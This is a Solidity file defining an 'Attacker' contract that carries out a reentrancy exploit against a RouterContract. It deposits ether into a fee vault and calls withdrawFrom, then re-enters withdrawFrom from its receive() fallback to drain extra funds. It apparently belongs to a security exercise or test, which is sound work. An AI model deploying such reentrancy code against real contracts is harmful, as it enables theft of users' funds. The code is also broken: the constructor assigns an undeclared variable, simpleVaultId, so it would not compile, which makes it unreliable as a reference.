// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "./RouterContract.sol";

contract Attacker {
    RouterContract public router;
    uint public feeVaultId;
    bool attacking;

    constructor(RouterContract _router, uint _feeVaultId, uint _simpleVaultId) {
        router = _router;
        feeVaultId = _feeVaultId;
        simpleVaultId=_simpleVaultId;
    }

    function attack() external payable {
        router.depositTo{value: msg.value}(feeVaultId);
        attacking = true;
        router.withdrawFrom(feeVaultId, msg.value);
    }

    receive() external payable {
        if ( attacking ) {
            router.withdrawFrom(feeVaultId, msg.value-(msg.value/2));
        }
    }
}